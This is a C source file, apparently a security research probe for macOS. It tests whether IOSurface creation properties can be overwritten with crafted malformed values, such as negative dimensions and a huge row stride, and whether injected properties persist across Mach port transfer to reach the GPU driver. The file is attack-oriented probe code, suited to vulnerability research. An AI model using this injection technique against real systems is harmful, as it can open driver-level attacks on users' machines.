/*
 * iosurface_propinject.c — IOSurface property injection attack vector probe
 *
 * Tests whether kIOSurfaceCreationProperties can be overwritten via
 * IOSurfaceSetValue, and whether crafted properties persist across
 * Mach port transfer (relevant to WindowServer/GPU driver consumption).
 *
 * Key finding from analysis: AGXMetalG17P calls
 *   IOSurfaceCopyValue(surface, kIOSurfaceCreationProperties)
 * to read the creation dictionary, then parses it with unsignedIntegerValue.
 * If this key is overwritable, GPU driver gets attacker-controlled values.
 *
 * Authorized security research tool for MacBook Neo (A18 Pro).
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <dlfcn.h>
#include <mach/mach.h>
#include <IOSurface/IOSurface.h>
#include <CoreFoundation/CoreFoundation.h>

/* Resolve the private kIOSurfaceCreationProperties key */
static CFStringRef get_creation_props_key(void) {
    /* Try to resolve from IOSurface framework */
    void *sym = dlsym(RTLD_DEFAULT, "kIOSurfaceCreationProperties");
    if (sym) {
        CFStringRef *key_ptr = (CFStringRef *)sym;
        return *key_ptr;
    }
    /* Fallback: use the string directly */
    return CFSTR("IOSurfaceCreationProperties");
}

static IOSurfaceRef create_test_surface(void) {
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    int width = 64, height = 64, bpr = 256, format = 'BGRA';
    CFNumberRef w = CFNumberCreate(NULL, kCFNumberIntType, &width);
    CFNumberRef h = CFNumberCreate(NULL, kCFNumberIntType, &height);
    CFNumberRef b = CFNumberCreate(NULL, kCFNumberIntType, &bpr);
    CFNumberRef f = CFNumberCreate(NULL, kCFNumberIntType, &format);
    CFDictionarySetValue(props, kIOSurfaceWidth, w);
    CFDictionarySetValue(props, kIOSurfaceHeight, h);
    CFDictionarySetValue(props, kIOSurfaceBytesPerRow, b);
    CFDictionarySetValue(props, kIOSurfacePixelFormat, f);
    IOSurfaceRef surf = IOSurfaceCreate(props);
    CFRelease(w); CFRelease(h); CFRelease(b); CFRelease(f); CFRelease(props);
    return surf;
}

static void print_cftype(const char *label, CFTypeRef val) {
    if (!val) {
        printf("  %s: NULL\n", label);
        return;
    }
    CFTypeID tid = CFGetTypeID(val);
    if (tid == CFDictionaryGetTypeID()) {
        CFIndex count = CFDictionaryGetCount(val);
        printf("  %s: CFDictionary (%ld entries)\n", label, (long)count);
        /* Print keys */
        const void **keys = malloc(sizeof(void *) * count);
        CFDictionaryGetKeysAndValues(val, keys, NULL);
        for (CFIndex i = 0; i < count && i < 10; i++) {
            char buf[256];
            CFStringGetCString(keys[i], buf, sizeof(buf), kCFStringEncodingUTF8);
            printf("    key[%ld]: %s\n", (long)i, buf);
        }
        free(keys);
    } else if (tid == CFNumberGetTypeID()) {
        int v;
        CFNumberGetValue(val, kCFNumberIntType, &v);
        printf("  %s: CFNumber = %d (0x%x)\n", label, v, v);
    } else if (tid == CFStringGetTypeID()) {
        char buf[256];
        CFStringGetCString(val, buf, sizeof(buf), kCFStringEncodingUTF8);
        printf("  %s: CFString = \"%s\"\n", label, buf);
    } else if (tid == CFDataGetTypeID()) {
        printf("  %s: CFData (%ld bytes)\n", label, (long)CFDataGetLength(val));
    } else {
        printf("  %s: CFType (typeID=%lu)\n", label, (unsigned long)tid);
    }
}

/* Test 1: Read original kIOSurfaceCreationProperties */
static void test_read_creation_props(IOSurfaceRef surf) {
    printf("=== Test 1: Read kIOSurfaceCreationProperties ===\n");

    CFStringRef key = get_creation_props_key();
    char keybuf[128];
    CFStringGetCString(key, keybuf, sizeof(keybuf), kCFStringEncodingUTF8);
    printf("  Key resolved: \"%s\"\n", keybuf);

    CFTypeRef val = IOSurfaceCopyValue(surf, key);
    print_cftype("Original creation props", val);
    if (val) CFRelease(val);

    /* Also try the string variant */
    CFTypeRef val2 = IOSurfaceCopyValue(surf, CFSTR("IOSurfaceCreationProperties"));
    print_cftype("Via string key", val2);
    if (val2) CFRelease(val2);
}

/* Test 2: Attempt to overwrite kIOSurfaceCreationProperties */
static void test_overwrite_creation_props(IOSurfaceRef surf) {
    printf("\n=== Test 2: Overwrite kIOSurfaceCreationProperties ===\n");

    CFStringRef key = get_creation_props_key();

    /* Build a crafted creation dictionary with manipulated values */
    CFMutableDictionaryRef crafted = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

    /* Set extreme values that would cause issues if parsed by GPU driver */
    int neg_width = -1, neg_height = -1, huge_bpr = 0x7FFFFFFF;
    int bad_format = 0xDEADBEEF;
    CFNumberRef cw = CFNumberCreate(NULL, kCFNumberIntType, &neg_width);
    CFNumberRef ch = CFNumberCreate(NULL, kCFNumberIntType, &neg_height);
    CFNumberRef cb = CFNumberCreate(NULL, kCFNumberIntType, &huge_bpr);
    CFNumberRef cf = CFNumberCreate(NULL, kCFNumberIntType, &bad_format);

    CFDictionarySetValue(crafted, kIOSurfaceWidth, cw);
    CFDictionarySetValue(crafted, kIOSurfaceHeight, ch);
    CFDictionarySetValue(crafted, kIOSurfaceBytesPerRow, cb);
    CFDictionarySetValue(crafted, kIOSurfacePixelFormat, cf);

    /* Add some plane info with bogus values */
    int plane_offset = 0xFFFFFFFF;
    CFNumberRef po = CFNumberCreate(NULL, kCFNumberIntType, &plane_offset);
    CFDictionarySetValue(crafted, CFSTR("IOSurfacePlaneInfo"), po);

    printf("  Attempting IOSurfaceSetValue with crafted creation dict...\n");
    IOSurfaceSetValue(surf, key, crafted);

    /* Read back */
    CFTypeRef readback = IOSurfaceCopyValue(surf, key);
    if (readback) {
        printf("  OVERWRITE SUCCEEDED!\n");
        print_cftype("Readback after overwrite", readback);

        /* Check if the crafted values are in the readback */
        if (CFGetTypeID(readback) == CFDictionaryGetTypeID()) {
            CFTypeRef rw = CFDictionaryGetValue(readback, kIOSurfaceWidth);
            if (rw && CFGetTypeID(rw) == CFNumberGetTypeID()) {
                int rwv;
                CFNumberGetValue(rw, kCFNumberIntType, &rwv);
                printf("  Readback Width: %d (0x%x) — %s\n",
                       rwv, rwv, rwv == -1 ? "CRAFTED VALUE!" : "original");
            }
        }
        CFRelease(readback);
    } else {
        printf("  Readback is NULL after overwrite attempt\n");

        /* Check if original was destroyed */
        CFTypeRef orig = IOSurfaceCopyValue(surf, key);
        printf("  Original still present? %s\n", orig ? "YES" : "NO (destroyed!)");
        if (orig) CFRelease(orig);
    }

    /* Verify kernel internal state unchanged */
    printf("  Kernel internal width: %zu (should still be 64)\n",
           IOSurfaceGetWidth(surf));
    printf("  Kernel internal height: %zu (should still be 64)\n",
           IOSurfaceGetHeight(surf));
    printf("  Kernel internal BPR: %zu (should still be 256)\n",
           IOSurfaceGetBytesPerRow(surf));

    CFRelease(cw); CFRelease(ch); CFRelease(cb); CFRelease(cf);
    CFRelease(po); CFRelease(crafted);
}

/* Test 3: Test property persistence across Mach port transfer */
static void test_mach_port_transfer(IOSurfaceRef surf) {
    printf("\n=== Test 3: Property Persistence Across Mach Port ===\n");

    /* Set a custom property */
    CFStringRef custom_key = CFSTR("AttackerControlled");
    CFStringRef custom_val = CFSTR("INJECTED_VALUE_12345");
    IOSurfaceSetValue(surf, custom_key, custom_val);

    /* Create Mach port */
    mach_port_t port = IOSurfaceCreateMachPort(surf);
    if (port == MACH_PORT_NULL) {
        printf("  Failed to create Mach port\n");
        return;
    }
    printf("  Created Mach port: 0x%x\n", port);

    /* Reconstruct from port (simulates cross-process receive) */
    IOSurfaceRef received = IOSurfaceLookupFromMachPort(port);
    if (!received) {
        printf("  Failed to lookup from Mach port\n");
        mach_port_deallocate(mach_task_self(), port);
        return;
    }
    printf("  Received surface from port: ID=%u\n", IOSurfaceGetID(received));

    /* Check if custom property survived */
    CFTypeRef got = IOSurfaceCopyValue(received, custom_key);
    if (got) {
        printf("  Custom property survived Mach port transfer!\n");
        print_cftype("Transferred property", got);
        CFRelease(got);
    } else {
        printf("  Custom property did NOT survive Mach port transfer\n");
    }

    /* Check if creation properties survived */
    CFStringRef cp_key = get_creation_props_key();
    CFTypeRef cp_val = IOSurfaceCopyValue(received, cp_key);
    if (cp_val) {
        printf("  kIOSurfaceCreationProperties survived transfer!\n");
        print_cftype("Creation props after transfer", cp_val);
        CFRelease(cp_val);
    } else {
        printf("  kIOSurfaceCreationProperties did NOT survive transfer\n");
    }

    CFRelease(received);
    mach_port_deallocate(mach_task_self(), port);
}

/* Test 4: Test bulk attachments */
static void test_bulk_attachments(IOSurfaceRef surf) {
    printf("\n=== Test 4: Bulk Attachments ===\n");

    /* Set multiple properties then try to read bulk */
    for (int i = 0; i < 5; i++) {
        char key[64];
        snprintf(key, sizeof(key), "BulkTest_%d", i);
        CFStringRef k = CFStringCreateWithCString(NULL, key, kCFStringEncodingUTF8);
        CFNumberRef v = CFNumberCreate(NULL, kCFNumberIntType, &i);
        IOSurfaceSetValue(surf, k, v);
        CFRelease(k); CFRelease(v);
    }

    /* Try IOSurfaceCopyAllValues to see all user properties */
    typedef CFDictionaryRef (*copyall_fn)(IOSurfaceRef);
    copyall_fn copyall = (copyall_fn)dlsym(RTLD_DEFAULT, "IOSurfaceCopyAllValues");
    if (copyall) {
        CFDictionaryRef all = copyall(surf);
        if (all) {
            CFIndex count = CFDictionaryGetCount(all);
            printf("  All values: %ld entries\n", (long)count);
            const void **keys = malloc(sizeof(void *) * count);
            CFDictionaryGetKeysAndValues(all, keys, NULL);
            for (CFIndex i = 0; i < count && i < 20; i++) {
                char buf[256];
                CFStringGetCString(keys[i], buf, sizeof(buf), kCFStringEncodingUTF8);
                printf("    key[%ld]: %s\n", (long)i, buf);
            }
            free(keys);
            CFRelease(all);
        } else {
            printf("  CopyAllValues returned NULL\n");
        }
    } else {
        printf("  IOSurfaceCopyAllValues not found via dlsym\n");
    }
}

/* Test 5: Enumerate all existing properties on a surface */
static void test_enumerate_properties(IOSurfaceRef surf) {
    printf("\n=== Test 5: Enumerate All Properties ===\n");

    /* Try well-known property keys */
    const char *keys[] = {
        "IOSurfaceCreationProperties",
        "IOSurfaceAllocSize",
        "IOSurfaceWidth",
        "IOSurfaceHeight",
        "IOSurfaceBytesPerRow",
        "IOSurfacePixelFormat",
        "IOSurfacePlaneInfo",
        "IOSurfaceIsGlobal",
        "IOSurfaceCacheMode",
        "IOSurfaceOffset",
        "IOSurfaceBytesPerElement",
        "IOSurfaceElementWidth",
        "IOSurfaceElementHeight",
        "IOSurfaceName",
        "IOSurfaceAddress",
        "IOSurfaceSubsamples",
        NULL
    };

    for (int i = 0; keys[i]; i++) {
        CFStringRef k = CFStringCreateWithCString(NULL, keys[i], kCFStringEncodingUTF8);
        CFTypeRef v = IOSurfaceCopyValue(surf, k);
        if (v) {
            print_cftype(keys[i], v);
            CFRelease(v);
        }
        CFRelease(k);
    }
}

int main(void) {
    printf("=== IOSurface Property Injection Attack Probe ===\n");
    printf("PID: %d, UID: %d\n\n", getpid(), getuid());

    IOSurfaceRef surf = create_test_surface();
    if (!surf) {
        printf("FATAL: Cannot create test surface\n");
        return 1;
    }
    printf("Created test surface: ID=%u, %zux%zu\n\n",
           IOSurfaceGetID(surf), IOSurfaceGetWidth(surf), IOSurfaceGetHeight(surf));

    fflush(stdout);
    test_read_creation_props(surf);
    fflush(stdout);
    test_overwrite_creation_props(surf);
    fflush(stdout);
    test_enumerate_properties(surf);
    fflush(stdout);
    test_mach_port_transfer(surf);
    fflush(stdout);
    test_bulk_attachments(surf);
    fflush(stdout);

    CFRelease(surf);
    printf("\n=== Done ===\n");
    return 0;
}
